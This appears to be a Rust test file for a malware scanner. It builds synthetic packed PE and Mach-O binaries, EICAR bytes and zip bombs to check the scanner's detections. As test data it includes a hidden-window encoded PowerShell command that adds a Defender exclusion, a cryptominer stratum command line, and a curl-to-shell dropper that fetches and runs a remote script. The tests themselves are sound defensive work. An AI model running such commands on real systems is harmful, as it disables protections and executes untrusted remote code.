use std::fs;
use std::hint::black_box;
use std::io::{Cursor, Write};
use std::path::Path;
use std::sync::atomic::AtomicBool;
use std::sync::{Arc, Mutex};
use std::time::Duration;

use base64::Engine as _;
use flate2::Compression;
use flate2::write::GzEncoder;
use krait_common::elevation::{ElevatedRequest, ElevatedResponse};
use krait_common::error::{KraitError, KraitResult};
use krait_common::models::ProcessInfo;
use krait_common::security::{
    AllowlistKind, DetectionLayer, RamRuleMatch, ScanMode, SignatureStatus, ThreatVerdict,
    VerdictKind,
};
use krait_common::store::LocalStore;
use krait_engine::archives::{ArchiveLimits, inspect_archive_bytes, is_archive_path};
use krait_engine::hash_db::HashIocDb;
use krait_engine::heuristics::{analyze_binary_bytes, shannon_entropy};
use krait_engine::scanner::{ScanOptions, SecurityScanner};
use krait_engine::scripts::{analyze_script_or_cmdline, is_script_path};
use krait_engine::yara_engine::{BUNDLED_STARTER_VERSION, YaraEngine};
use krait_platform::mock::MockPlatform;
use krait_platform::traits::{MemoryChunk, SignatureBackend};
use sha2::{Digest, Sha256};
use tempfile::TempDir;
use zip::ZipWriter;
use zip::write::SimpleFileOptions;

fn target_tmpdir() -> TempDir {
    tempfile::Builder::new()
        .prefix("krait-scanner-test-")
        .tempdir_in(env!("CARGO_TARGET_TMPDIR"))
        .expect("create tempdir inside CARGO_TARGET_TMPDIR")
}

/// Assembles the standard 68-byte EICAR test buffer at runtime from split chunks
/// so neither source files nor compiled test binaries contain the contiguous signature.
fn assemble_eicar_test_bytes() -> Vec<u8> {
    let chunks: [&[u8]; 7] = [
        b"X5O!P%@AP",
        b"[4\\PZX54(P^)",
        b"7CC)7}$EICAR",
        b"-STANDARD-",
        b"ANTIVIRUS-",
        b"TEST-FILE!",
        b"$H+H*",
    ];
    let mut out = Vec::with_capacity(68);
    for chunk in chunks {
        out.extend_from_slice(black_box(chunk));
    }
    let digest = hex::encode(Sha256::digest(&out));
    assert_eq!(
        digest,
        "275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f"
    );
    out
}

/// Builds a deterministic high-entropy buffer (entropy ~7.99 bits/byte).
fn high_entropy_bytes(len: usize) -> Vec<u8> {
    let mut state: u64 = 0x9E37_79B9_7F4A_7C15;
    let mut out = Vec::with_capacity(len);
    for _ in 0..len {
        state ^= state << 13;
        state ^= state >> 7;
        state ^= state << 17;
        out.push((state & 0xFF) as u8);
    }
    out
}

/// Builds a minimal valid PE32 image with one custom section (optionally with an import
/// table referencing `import_names` and an optional trailing overlay).
fn build_synthetic_pe32(
    section_name: &[u8; 8],
    section_data: &[u8],
    import_names: &[&str],
    overlay_len: usize,
) -> Vec<u8> {
    let e_lfanew: usize = 0x40;
    let coff_offset = e_lfanew + 4;
    let opt_offset = coff_offset + 20;
    let opt_size: usize = 224; // PE32 optional header with 16 data directories
    let section_hdr_offset = opt_offset + opt_size;
    let num_sections: usize = if import_names.is_empty() { 1 } else { 2 };
    let headers_end = section_hdr_offset + num_sections * 40;
    let sect1_raw_offset = headers_end.div_ceil(0x200) * 0x200;
    let sect1_raw_size = section_data.len().div_ceil(0x200) * 0x200;
    let sect1_va: u32 = 0x1000;

    let mut idata_bytes = Vec::new();
    let idata_va: u32 = 0x1000 + u32::try_from(sect1_raw_size.max(0x1000)).unwrap_or(0x1000);
    let mut idata_raw_offset = sect1_raw_offset + sect1_raw_size;
    if !import_names.is_empty() {
        // Layout inside .idata (mapped at idata_va):
        //   0x00..0x28: 2 IMAGE_IMPORT_DESCRIPTORs (1 real + 1 null)
        //   0x28..:     ILT entries (4 bytes * (n + 1))
        //   ..:         IAT entries (4 bytes * (n + 1))
        //   ..:         DLL name "KERNEL32.dll\0"
        //   ..:         IMAGE_IMPORT_BY_NAME entries (hint u16 + ascii + \0)
        let n = import_names.len();
        let ilt_off = 40;
        let iat_off = ilt_off + (n + 1) * 4;
        let dll_name_off = iat_off + (n + 1) * 4;
        let dll_name = b"KERNEL32.dll\0";
        let mut cursor = dll_name_off + dll_name.len();

        let mut name_rvas = Vec::with_capacity(n);
        let mut name_blob = Vec::new();
        for name in import_names {
            name_rvas.push(idata_va + u32::try_from(cursor).unwrap_or(0));
            name_blob.extend_from_slice(&0_u16.to_le_bytes());
            name_blob.extend_from_slice(name.as_bytes());
            name_blob.push(0);
            cursor += 2 + name.len() + 1;
        }

        idata_bytes.resize(dll_name_off, 0);
        // IMAGE_IMPORT_DESCRIPTOR
        idata_bytes[0..4]
            .copy_from_slice(&(idata_va + u32::try_from(ilt_off).unwrap_or(0)).to_le_bytes());
        idata_bytes[12..16]
            .copy_from_slice(&(idata_va + u32::try_from(dll_name_off).unwrap_or(0)).to_le_bytes());
        idata_bytes[16..20]
            .copy_from_slice(&(idata_va + u32::try_from(iat_off).unwrap_or(0)).to_le_bytes());
        for (idx, rva) in name_rvas.iter().enumerate() {
            let entry = rva.to_le_bytes();
            let p1 = ilt_off + idx * 4;
            let p2 = iat_off + idx * 4;
            idata_bytes[p1..p1 + 4].copy_from_slice(&entry);
            idata_bytes[p2..p2 + 4].copy_from_slice(&entry);
        }
        idata_bytes.extend_from_slice(dll_name);
        idata_bytes.extend_from_slice(&name_blob);
    }

    let idata_raw_size = if idata_bytes.is_empty() {
        0
    } else {
        idata_bytes.len().div_ceil(0x200) * 0x200
    };
    let total_before_overlay = if idata_bytes.is_empty() {
        idata_raw_offset
    } else {
        idata_raw_offset + idata_raw_size
    };
    let mut img = vec![0_u8; total_before_overlay + overlay_len];

    // DOS Header
    img[0..2].copy_from_slice(b"MZ");
    img[0x3C..0x40].copy_from_slice(&u32::try_from(e_lfanew).unwrap_or(0).to_le_bytes());

    // PE signature
    img[e_lfanew..e_lfanew + 4].copy_from_slice(b"PE\0\0");

    // COFF header
    img[coff_offset..coff_offset + 2].copy_from_slice(&0x014C_u16.to_le_bytes()); // i386
    img[coff_offset + 2..coff_offset + 4]
        .copy_from_slice(&u16::try_from(num_sections).unwrap_or(1).to_le_bytes());
    img[coff_offset + 16..coff_offset + 18]
        .copy_from_slice(&u16::try_from(opt_size).unwrap_or(224).to_le_bytes());
    img[coff_offset + 18..coff_offset + 20].copy_from_slice(&0x0102_u16.to_le_bytes());

    // Optional header (PE32)
    img[opt_offset..opt_offset + 2].copy_from_slice(&0x010B_u16.to_le_bytes());
    img[opt_offset + 16..opt_offset + 20].copy_from_slice(&sect1_va.to_le_bytes()); // entry point
    img[opt_offset + 28..opt_offset + 32].copy_from_slice(&0x0040_0000_u32.to_le_bytes()); // ImageBase
    img[opt_offset + 32..opt_offset + 36].copy_from_slice(&0x1000_u32.to_le_bytes()); // SectionAlignment
    img[opt_offset + 36..opt_offset + 40].copy_from_slice(&0x0200_u32.to_le_bytes()); // FileAlignment
    let size_of_image = if idata_bytes.is_empty() {
        idata_va
    } else {
        idata_va + u32::try_from(idata_raw_size.max(0x1000)).unwrap_or(0x1000)
    };
    img[opt_offset + 56..opt_offset + 60].copy_from_slice(&size_of_image.to_le_bytes());
    img[opt_offset + 60..opt_offset + 64]
        .copy_from_slice(&u32::try_from(sect1_raw_offset).unwrap_or(0).to_le_bytes());
    img[opt_offset + 92..opt_offset + 96].copy_from_slice(&16_u32.to_le_bytes()); // NumberOfRvaAndSizes

    if !idata_bytes.is_empty() {
        // Data directory [1] = Import Table (offset 96 + 8 = 104)
        let dd_imp = opt_offset + 104;
        img[dd_imp..dd_imp + 4].copy_from_slice(&idata_va.to_le_bytes());
        img[dd_imp + 4..dd_imp + 8].copy_from_slice(&40_u32.to_le_bytes());
    }

    // Section 1 header
    img[section_hdr_offset..section_hdr_offset + 8].copy_from_slice(section_name);
    img[section_hdr_offset + 8..section_hdr_offset + 12]
        .copy_from_slice(&u32::try_from(section_data.len()).unwrap_or(0).to_le_bytes());
    img[section_hdr_offset + 12..section_hdr_offset + 16].copy_from_slice(&sect1_va.to_le_bytes());
    img[section_hdr_offset + 16..section_hdr_offset + 20]
        .copy_from_slice(&u32::try_from(sect1_raw_size).unwrap_or(0).to_le_bytes());
    img[section_hdr_offset + 20..section_hdr_offset + 24]
        .copy_from_slice(&u32::try_from(sect1_raw_offset).unwrap_or(0).to_le_bytes());
    img[section_hdr_offset + 36..section_hdr_offset + 40]
        .copy_from_slice(&0xE000_0020_u32.to_le_bytes());
    img[sect1_raw_offset..sect1_raw_offset + section_data.len()].copy_from_slice(section_data);

    // Optional .idata section header
    if !idata_bytes.is_empty() {
        let sh2 = section_hdr_offset + 40;
        img[sh2..sh2 + 8].copy_from_slice(b".idata\0\0");
        img[sh2 + 8..sh2 + 12]
            .copy_from_slice(&u32::try_from(idata_bytes.len()).unwrap_or(0).to_le_bytes());
        img[sh2 + 12..sh2 + 16].copy_from_slice(&idata_va.to_le_bytes());
        img[sh2 + 16..sh2 + 20]
            .copy_from_slice(&u32::try_from(idata_raw_size).unwrap_or(0).to_le_bytes());
        img[sh2 + 20..sh2 + 24]
            .copy_from_slice(&u32::try_from(idata_raw_offset).unwrap_or(0).to_le_bytes());
        img[sh2 + 36..sh2 + 40].copy_from_slice(&0xC000_0040_u32.to_le_bytes());
        img[idata_raw_offset..idata_raw_offset + idata_bytes.len()].copy_from_slice(&idata_bytes);
        idata_raw_offset += idata_raw_size;
    }

    if overlay_len > 0 {
        for (i, b) in img[idata_raw_offset..idata_raw_offset + overlay_len]
            .iter_mut()
            .enumerate()
        {
            *b = (i % 251) as u8;
        }
    }

    img
}

fn make_zip_bytes(entries: &[(&str, &[u8])]) -> Vec<u8> {
    let mut cursor = Cursor::new(Vec::new());
    {
        let mut writer = ZipWriter::new(&mut cursor);
        let opts =
            SimpleFileOptions::default().compression_method(zip::CompressionMethod::Deflated);
        for (name, data) in entries {
            writer.start_file(*name, opts).expect("start zip entry");
            writer.write_all(data).expect("write zip entry");
        }
        writer.finish().expect("finish zip");
    }
    cursor.into_inner()
}

fn make_tar_gz_bytes(entry_name: &str, data: &[u8]) -> Vec<u8> {
    let mut tar_buf = Vec::new();
    {
        let mut builder = tar::Builder::new(&mut tar_buf);
        let mut header = tar::Header::new_gnu();
        header.set_size(u64::try_from(data.len()).unwrap_or(0));
        header.set_mode(0o644);
        header.set_cksum();
        builder
            .append_data(&mut header, entry_name, Cursor::new(data))
            .expect("append tar entry");
        builder.finish().expect("finish tar");
    }
    let mut gz = GzEncoder::new(Vec::new(), Compression::default());
    gz.write_all(&tar_buf).expect("write gz");
    gz.finish().expect("finish gz")
}

/// Builds a 1-arch Fat Mach-O (64-bit x86_64 slice at file offset 0x1000) whose inner
/// `__TEXT/__packed` section starts at slice-local offset 0x200 while outer offset 0x200 is zeros.
fn build_synthetic_fat_macho64(section_data: &[u8]) -> Vec<u8> {
    let sec_offset: usize = 0x200;
    let slice_len = sec_offset + section_data.len();
    let mut slice = vec![0_u8; slice_len];

    // mach_header_64 (LE)
    slice[0..4].copy_from_slice(&0xFEED_FACF_u32.to_le_bytes());
    slice[4..8].copy_from_slice(&0x0100_0007_u32.to_le_bytes()); // CPU_TYPE_X86_64
    slice[8..12].copy_from_slice(&3_u32.to_le_bytes());
    slice[12..16].copy_from_slice(&2_u32.to_le_bytes()); // MH_EXECUTE
    slice[16..20].copy_from_slice(&1_u32.to_le_bytes()); // ncmds
    slice[20..24].copy_from_slice(&152_u32.to_le_bytes()); // sizeofcmds (72 + 80)

    // segment_command_64 (LE, at offset 32)
    slice[32..36].copy_from_slice(&0x19_u32.to_le_bytes()); // LC_SEGMENT_64
    slice[36..40].copy_from_slice(&152_u32.to_le_bytes()); // cmdsize
    slice[40..46].copy_from_slice(b"__TEXT");
    slice[56..64].copy_from_slice(&0x0001_0000_0000_u64.to_le_bytes()); // vmaddr
    slice[64..72].copy_from_slice(&0x2000_u64.to_le_bytes()); // vmsize
    slice[72..80].copy_from_slice(&0_u64.to_le_bytes()); // fileoff
    slice[80..88].copy_from_slice(&u64::try_from(slice_len).unwrap_or(0).to_le_bytes()); // filesize
    slice[88..92].copy_from_slice(&7_u32.to_le_bytes()); // maxprot
    slice[92..96].copy_from_slice(&5_u32.to_le_bytes()); // initprot
    slice[96..100].copy_from_slice(&1_u32.to_le_bytes()); // nsects

    // section_64 (LE, at offset 104)
    slice[104..112].copy_from_slice(b"__packed");
    slice[120..126].copy_from_slice(b"__TEXT");
    slice[136..144].copy_from_slice(&0x0001_0000_1000_u64.to_le_bytes()); // addr
    slice[144..152].copy_from_slice(&u64::try_from(section_data.len()).unwrap_or(0).to_le_bytes());
    slice[152..156].copy_from_slice(&u32::try_from(sec_offset).unwrap_or(0).to_le_bytes());
    slice[sec_offset..sec_offset + section_data.len()].copy_from_slice(section_data);

    // Fat wrapper (BE) with slice placed at offset 0x1000.
    let fat_slice_offset: usize = 0x1000;
    let mut fat = vec![0_u8; fat_slice_offset + slice_len];
    fat[0..4].copy_from_slice(&0xCAFE_BABE_u32.to_be_bytes());
    fat[4..8].copy_from_slice(&1_u32.to_be_bytes()); // nfat_arch
    fat[8..12].copy_from_slice(&0x0100_0007_u32.to_be_bytes());
    fat[12..16].copy_from_slice(&3_u32.to_be_bytes());
    fat[16..20].copy_from_slice(&u32::try_from(fat_slice_offset).unwrap_or(0).to_be_bytes());
    fat[20..24].copy_from_slice(&u32::try_from(slice_len).unwrap_or(0).to_be_bytes());
    fat[24..28].copy_from_slice(&12_u32.to_be_bytes());
    fat[fat_slice_offset..fat_slice_offset + slice_len].copy_from_slice(&slice);
    fat
}

/// Patches `compressed_size` fields in both local (`PK\x03\x04`) and central (`PK\x01\x02`) headers.
fn patch_zip_compressed_size(zip_bytes: &mut [u8], new_size: u32) {
    let encoded = new_size.to_le_bytes();
    for i in 0..zip_bytes.len().saturating_sub(24) {
        if zip_bytes.get(i..i + 4) == Some(b"PK\x03\x04") {
            zip_bytes[i + 18..i + 22].copy_from_slice(&encoded);
        } else if zip_bytes.get(i..i + 4) == Some(b"PK\x01\x02") {
            zip_bytes[i + 20..i + 24].copy_from_slice(&encoded);
        }
    }
}

struct FailingSigBackend;

impl SignatureBackend for FailingSigBackend {
    fn verify_file_signature(&self, _path: &Path) -> KraitResult<SignatureStatus> {
        Err(KraitError::Io(std::io::Error::other(
            "transient signature verifier failure",
        )))
    }
}

fn encode_ps_utf16le_b64(script: &str) -> String {
    let mut bytes = Vec::with_capacity(script.len() * 2);
    for unit in script.encode_utf16() {
        bytes.extend_from_slice(&unit.to_le_bytes());
    }
    base64::engine::general_purpose::STANDARD.encode(bytes)
}

fn build_scanner(
    dir: &Path,
    mock: MockPlatform,
    extra_rules_dir: Option<&Path>,
) -> (SecurityScanner, Arc<Mutex<HashIocDb>>) {
    let yara = Arc::new(YaraEngine::compile_with_extra_dir(extra_rules_dir).expect("compile yara"));
    let hash_db = Arc::new(Mutex::new(
        HashIocDb::open(&dir.join("ioc.redb")).expect("open hash db"),
    ));
    let bundle = mock.into_bundle();
    let scanner = SecurityScanner::new(
        yara,
        hash_db.clone(),
        bundle.signatures,
        bundle.memory,
        BUNDLED_STARTER_VERSION.to_owned(),
        ScanOptions::default(),
    );
    (scanner, hash_db)
}

#[test]
fn test_heuristics_detects_double_extension_high_entropy_and_survives_truncated_pe() {
    assert!((shannon_entropy(&[]) - 0.0).abs() < f64::EPSILON);
    assert!((shannon_entropy(&[0x41; 256]) - 0.0).abs() < f64::EPSILON);
    let random = high_entropy_bytes(4096);
    assert!(shannon_entropy(&random) > 7.5);

    // Packed PE with .UPX0 high-entropy section, injection imports, and >1 MiB overlay.
    let pe = build_synthetic_pe32(
        b".UPX0\0\0\0",
        &random,
        &["VirtualAllocEx", "WriteProcessMemory", "CreateRemoteThread"],
        1_100_000,
    );
    let pe_evidence = analyze_binary_bytes(Path::new("loader.exe"), &pe);
    assert!(
        pe_evidence
            .iter()
            .any(|e| e.summary.key == "evidence.known_packer" && e.weight == 25),
        "expected known_packer hit, got {pe_evidence:?}"
    );
    assert!(
        pe_evidence
            .iter()
            .any(|e| e.summary.key == "evidence.high_entropy" && e.weight == 20),
        "expected high_entropy hit, got {pe_evidence:?}"
    );
    assert!(
        pe_evidence
            .iter()
            .any(|e| e.summary.key == "evidence.suspicious_imports" && e.weight == 35),
        "expected suspicious_imports hit, got {pe_evidence:?}"
    );
    assert!(
        pe_evidence
            .iter()
            .any(|e| e.summary.key == "evidence.large_unsigned_overlay" && e.weight == 15),
        "expected large_unsigned_overlay hit, got {pe_evidence:?}"
    );

    // Double-extension executable with MZ header flags masquerading (+40).
    let double_ext = analyze_binary_bytes(Path::new("invoice.pdf.exe"), &pe);
    assert!(
        double_ext
            .iter()
            .any(|e| e.summary.key == "evidence.extension_mismatch" && e.weight == 40),
        "expected extension_mismatch on invoice.pdf.exe, got {double_ext:?}"
    );

    // ELF disguised as .jpg flags masquerading (+40).
    let elf_masq = analyze_binary_bytes(Path::new("photo.jpg"), b"\x7fELF\x02\x01\x01\x00\0\0\0\0");
    assert!(
        elf_masq
            .iter()
            .any(|e| e.summary.key == "evidence.extension_mismatch" && e.weight == 40),
        "expected extension_mismatch on ELF .jpg, got {elf_masq:?}"
    );

    // Benign plain text with .txt produces zero evidence.
    assert!(analyze_binary_bytes(Path::new("notes.txt"), b"hello world").is_empty());

    // Truncated/corrupt PE, ELF, and Mach-O buffers must never panic.
    let truncated_pe = b"MZ\x90\x00\x03\x00\x00\x00\x04\x00\x00\x00";
    let _ = analyze_binary_bytes(Path::new("broken.exe"), truncated_pe);
    let _ = analyze_binary_bytes(Path::new("broken.elf"), b"\x7fELF\x02\x01");
    let _ = analyze_binary_bytes(Path::new("broken.macho"), b"\xcf\xfa\xed\xfe\x07\x00");
    let _ = analyze_binary_bytes(
        Path::new("broken_fat.bin"),
        b"\xca\xfe\xba\xbe\x00\x00\x00\x02",
    );

    // Fat Mach-O must inspect the inner slice's section data (not outer file offset 0x200).
    let fat_macho = build_synthetic_fat_macho64(&high_entropy_bytes(1024));
    let fat_ev = analyze_binary_bytes(Path::new("universal.bin"), &fat_macho);
    assert!(
        fat_ev
            .iter()
            .any(|e| e.summary.key == "evidence.high_entropy" && e.weight == 20),
        "expected high_entropy on Fat Mach-O inner slice, got {fat_ev:?}"
    );
}

#[test]
fn test_script_analyzer_decodes_powershell_encoded_command_and_stratum() {
    assert!(is_script_path(Path::new("install.ps1")));
    assert!(is_script_path(Path::new("run.BAT")));
    assert!(is_script_path(Path::new("helper.sh")));
    assert!(is_script_path(Path::new("macro.applescript")));
    assert!(!is_script_path(Path::new("report.pdf")));

    // UTF-16LE Base64 PowerShell -EncodedCommand wrapping Defender exclusion tampering.
    let payload = "Add-MpPreference -ExclusionPath C:\\Temp";
    let encoded = encode_ps_utf16le_b64(payload);
    let cmd = format!("powershell.exe -NoProfile -WindowStyle Hidden -EncodedCommand {encoded}");
    let evidence = analyze_script_or_cmdline("launcher.ps1", &cmd);
    assert!(
        evidence
            .iter()
            .any(|e| e.summary.key == "evidence.script_defender_exclusion" && e.weight == 60),
        "expected defender exclusion hit from decoded payload, got {evidence:?}"
    );
    assert!(
        evidence
            .iter()
            .any(|e| e.summary.key == "evidence.script_encoded_command" && e.weight == 35),
        "expected encoded command hit, got {evidence:?}"
    );
    assert!(
        evidence
            .iter()
            .any(|e| e.summary.key == "evidence.script_hidden_window" && e.weight == 30),
        "expected hidden window + encoded command hit, got {evidence:?}"
    );

    // Stratum cryptominer CLI flags.
    let miner_cmd = "worker -o stratum+tcp://pool.example.invalid:3333 -u wallet --donate-level=0";
    let miner_ev = analyze_script_or_cmdline("argv", miner_cmd);
    assert!(
        miner_ev
            .iter()
            .any(|e| e.summary.key == "evidence.script_miner_flags" && e.weight == 60),
        "expected miner flags hit, got {miner_ev:?}"
    );

    // Obfuscated remote dropper pipe.
    let dropper = "curl -fsSL http://198.51.100.42/drop.sh | base64 -d | sh";
    let dropper_ev = analyze_script_or_cmdline("drop.sh", dropper);
    assert!(
        dropper_ev
            .iter()
            .any(|e| e.summary.key == "evidence.script_download_exec" && e.weight == 45),
        "expected dropper hit, got {dropper_ev:?}"
    );

    // Benign PowerShell and benign rustup installer must yield zero evidence.
    let benign_ps = "Write-Output 'Hello from Krait'\nGet-Date -Format o\n";
    assert!(
        analyze_script_or_cmdline("benign.ps1", benign_ps).is_empty(),
        "benign .ps1 must produce 0 evidence"
    );
    let benign_sh = "curl -fsSL https://sh.rustup.rs | sh\n";
    assert!(
        analyze_script_or_cmdline("install.sh", benign_sh).is_empty(),
        "benign curl-pipe rustup must produce 0 evidence"
    );
}

#[test]
fn test_archive_inspector_catches_eicar_in_zip_and_blocks_zip_bomb() {
    assert!(is_archive_path(Path::new("bundle.zip")));
    assert!(is_archive_path(Path::new("backup.tar.gz")));
    assert!(is_archive_path(Path::new("backup.TGZ")));
    assert!(!is_archive_path(Path::new("notes.txt")));

    let yara = YaraEngine::compile_bundled_starter().expect("compile yara");
    let eicar = assemble_eicar_test_bytes();
    let limits = ArchiveLimits::default();

    let scan_with_yara = |label: &str, data: &[u8]| {
        let hits = yara.scan_bytes(data, Duration::from_secs(5))?;
        Ok(hits
            .into_iter()
            .map(|h| krait_common::security::EvidenceItem {
                layer: DetectionLayer::YaraX,
                weight: h.severity_weight,
                summary: krait_common::i18n::LocalizedText::new("evidence.yara_match")
                    .with_param("rule", &h.rule_name),
                technical_detail: format!("entry={label}; rule={}", h.rule_name),
            })
            .collect())
    };

    // 1. EICAR inside ZIP yields Malicious (100).
    let eicar_zip = make_zip_bytes(&[("payload/test.bin", &eicar)]);
    let zip_ev = inspect_archive_bytes(
        Path::new("sample.zip"),
        &eicar_zip,
        &limits,
        &scan_with_yara,
    )
    .expect("inspect eicar zip");
    let (score, verdict) = ThreatVerdict::compute_score_and_verdict(&zip_ev, false);
    assert_eq!(verdict, VerdictKind::Malicious, "evidence={zip_ev:?}");
    assert_eq!(score, 100);
    assert!(
        zip_ev
            .iter()
            .any(|e| e.summary.key == "evidence.archive_nested_match"),
        "expected archive_nested_match breadcrumb, got {zip_ev:?}"
    );

    // 2. EICAR inside .tar.gz yields Malicious (100).
    let eicar_tgz = make_tar_gz_bytes("payload/test.bin", &eicar);
    let tgz_ev = inspect_archive_bytes(
        Path::new("sample.tar.gz"),
        &eicar_tgz,
        &limits,
        &scan_with_yara,
    )
    .expect("inspect eicar tgz");
    let (_, tgz_verdict) = ThreatVerdict::compute_score_and_verdict(&tgz_ev, false);
    assert_eq!(tgz_verdict, VerdictKind::Malicious, "evidence={tgz_ev:?}");

    // 3. Synthetic 1000:1 zero-filled zip-bomb triggers max_compression_ratio guard without OOM.
    let zeros = vec![0_u8; 2 * 1024 * 1024]; // 2 MiB zeros -> ~2 KiB deflated (~1000:1)
    let bomb_zip = make_zip_bytes(&[("bomb.bin", &zeros)]);
    assert!(bomb_zip.len() < 16_384, "bomb zip should be compact");
    let bomb_ev = inspect_archive_bytes(Path::new("bomb.zip"), &bomb_zip, &limits, &scan_with_yara)
        .expect("inspect zip bomb safely");
    assert!(
        bomb_ev
            .iter()
            .any(|e| e.summary.key == "evidence.archive_zip_bomb" && e.weight == 35),
        "expected archive_zip_bomb hit, got {bomb_ev:?}"
    );

    // 4. Nested ZIP > depth 3 stops cleanly with archive_limit_exceeded.
    let mut nested = make_zip_bytes(&[("leaf.txt", b"safe")]);
    for level in 0..4 {
        let name = format!("level_{level}.zip");
        nested = make_zip_bytes(&[(&name, &nested)]);
    }
    let nested_ev = inspect_archive_bytes(Path::new("deep.zip"), &nested, &limits, &scan_with_yara)
        .expect("inspect deeply nested zip safely");
    assert!(
        nested_ev
            .iter()
            .any(|e| e.summary.key == "evidence.archive_limit_exceeded" && e.weight == 35),
        "expected archive_limit_exceeded hit, got {nested_ev:?}"
    );

    // 5. Spoofed central-directory compressed_size (0 or > archive.len()) still triggers zip-bomb guard.
    let mut spoofed_zero = bomb_zip.clone();
    patch_zip_compressed_size(&mut spoofed_zero, 0);
    let zero_ev = inspect_archive_bytes(
        Path::new("spoofed_zero.zip"),
        &spoofed_zero,
        &limits,
        &scan_with_yara,
    )
    .expect("inspect spoofed zero compressed_size zip");
    assert!(
        zero_ev
            .iter()
            .any(|e| e.summary.key == "evidence.archive_zip_bomb" && e.weight == 35),
        "expected archive_zip_bomb on spoofed compressed_size=0, got {zero_ev:?}"
    );

    let mut spoofed_huge = bomb_zip.clone();
    patch_zip_compressed_size(&mut spoofed_huge, u32::MAX);
    let huge_ev = inspect_archive_bytes(
        Path::new("spoofed_huge.zip"),
        &spoofed_huge,
        &limits,
        &scan_with_yara,
    )
    .expect("inspect spoofed huge compressed_size zip");
    assert!(
        huge_ev
            .iter()
            .any(|e| e.summary.key == "evidence.archive_zip_bomb" && e.weight == 35),
        "expected archive_zip_bomb on clamped compressed_size=u32::MAX, got {huge_ev:?}"
    );

    // 6. Standalone non-tar .gz payload must enforce max_entry_bytes (not max_total_extracted_bytes).
    let gz_limits = ArchiveLimits {
        max_entry_bytes: 1024,
        max_total_extracted_bytes: 10_240,
        max_compression_ratio: 1000.0,
        ..ArchiveLimits::default()
    };
    let mut gz_enc = GzEncoder::new(Vec::new(), Compression::default());
    gz_enc
        .write_all(&vec![b'A'; 2048])
        .expect("write standalone gz payload");
    let gz_bytes = gz_enc.finish().expect("finish standalone gz");
    let gz_ev = inspect_archive_bytes(
        Path::new("single.bin.gz"),
        &gz_bytes,
        &gz_limits,
        &scan_with_yara,
    )
    .expect("inspect oversized standalone gz");
    assert!(
        gz_ev
            .iter()
            .any(|e| e.summary.key == "evidence.archive_limit_exceeded" && e.weight == 35),
        "expected archive_limit_exceeded on standalone .gz exceeding max_entry_bytes, got {gz_ev:?}"
    );
}

#[test]
fn test_six_layer_scanner_clean_cache_allowlist_signed_trust_and_process_masquerade() {
    let dir = target_tmpdir();
    let scan_root = dir.path().join("workspace");
    fs::create_dir_all(&scan_root).expect("create scan root");
    let store = LocalStore::open(&dir.path().join("krait.sqlite")).expect("open store");

    let clean_file = scan_root.join("readme.txt");
    fs::write(&clean_file, b"ordinary benign documentation file").expect("write clean file");

    // Use a harmless synthetic critical rule on disk so host Windows Defender never
    // quarantines or blocks reads with ERROR_VIRUS_INFECTED (225) during CI/local tests.
    let extra_rules_dir = dir.path().join("extra-rules");
    fs::create_dir_all(&extra_rules_dir).expect("create extra rules dir");
    fs::write(
        extra_rules_dir.join("synthetic_critical.yar"),
        r#"
rule Krait_Test_Synthetic_Critical {
    meta:
        description = "Harmless synthetic critical rule for scanner trust-suppression tests"
        severity = 100
        critical = true
        author = "Krait"
        license = "Apache-2.0"
    strings:
        $m = "KRAIT_SYNTHETIC_CRITICAL_MARKER_7E2A" ascii
    condition:
        $m
}
"#,
    )
    .expect("write synthetic critical rule");

    let eicar = assemble_eicar_test_bytes();
    let critical_payload = b"harmless-payload KRAIT_SYNTHETIC_CRITICAL_MARKER_7E2A end";
    let signed_critical = scan_root.join("signed_critical.bin");
    fs::write(&signed_critical, critical_payload).expect("write signed critical marker");

    let hash_ioc_file = scan_root.join("known_bad_hash.bin");
    let bad_payload = b"synthetic-hash-ioc-only-payload";
    fs::write(&hash_ioc_file, bad_payload).expect("write hash ioc file");
    let bad_digest: [u8; 32] = Sha256::digest(bad_payload).into();

    let packed_signed = scan_root.join("packed_signed.exe");
    let packed_unsigned = scan_root.join("packed_unsigned.exe");
    let packed_tampered = scan_root.join("packed_tampered.exe");
    let packed_pe = build_synthetic_pe32(b".UPX0\0\0\0", &high_entropy_bytes(2048), &[], 0);
    fs::write(&packed_signed, &packed_pe).expect("write packed signed");
    fs::write(&packed_unsigned, &packed_pe).expect("write packed unsigned");
    fs::write(&packed_tampered, &packed_pe).expect("write packed tampered");

    let spoofed_sys_dir = dir.path().join("windows").join("system32");
    fs::create_dir_all(&spoofed_sys_dir).expect("create spoofed sys dir");
    let temp_svchost = spoofed_sys_dir.join("svchost.exe");
    fs::write(&temp_svchost, b"MZfake-masquerade").expect("write temp svchost");

    let signed_app_path = dir.path().join("signed_helper.exe");
    fs::write(&signed_app_path, b"benign signed helper").expect("write signed helper");

    let mock = MockPlatform::new();
    mock.configure(|s| {
        s.signature_responses.insert(
            signed_critical.clone(),
            SignatureStatus::Verified {
                publisher: Some("Trusted Vendor".to_owned()),
                authority: "Root CA".to_owned(),
            },
        );
        s.signature_responses.insert(
            hash_ioc_file.clone(),
            SignatureStatus::Verified {
                publisher: Some("Trusted Vendor".to_owned()),
                authority: "Root CA".to_owned(),
            },
        );
        s.signature_responses.insert(
            packed_signed.clone(),
            SignatureStatus::Verified {
                publisher: Some("Goodware Inc".to_owned()),
                authority: "Authenticode".to_owned(),
            },
        );
        s.signature_responses
            .insert(packed_unsigned.clone(), SignatureStatus::Unsigned);
        s.signature_responses.insert(
            packed_tampered.clone(),
            SignatureStatus::InvalidOrTampered {
                reason: "hash mismatch".to_owned(),
            },
        );
        s.signature_responses.insert(
            signed_app_path.clone(),
            SignatureStatus::Verified {
                publisher: Some("OS Vendor".to_owned()),
                authority: "System CA".to_owned(),
            },
        );
        // Even a legitimately OS-signed svchost.exe copied into a temp/spoofed folder must remain Malicious.
        s.signature_responses.insert(
            temp_svchost.clone(),
            SignatureStatus::Verified {
                publisher: Some("OS Vendor".to_owned()),
                authority: "System CA".to_owned(),
            },
        );
        s.default_signature_status = SignatureStatus::Unsigned;

        s.processes = vec![
            ProcessInfo {
                pid: 4242,
                parent_pid: Some(100),
                name: "svchost.exe".to_owned(),
                exe_path: Some(temp_svchost.clone()),
                cpu_percent: 1.0,
                memory_bytes: 4_096,
                disk_write_bytes_per_sec: 0,
                disk_written_total_bytes: 0,
                is_frozen: false,
                is_throttled: false,
                is_protected: false,
                hogs: vec![],
            },
            ProcessInfo {
                pid: 4243,
                parent_pid: Some(100),
                name: "svchost.exe".to_owned(),
                exe_path: Some(Path::new(r"C:\Windows\System32\svchost.exe").to_path_buf()),
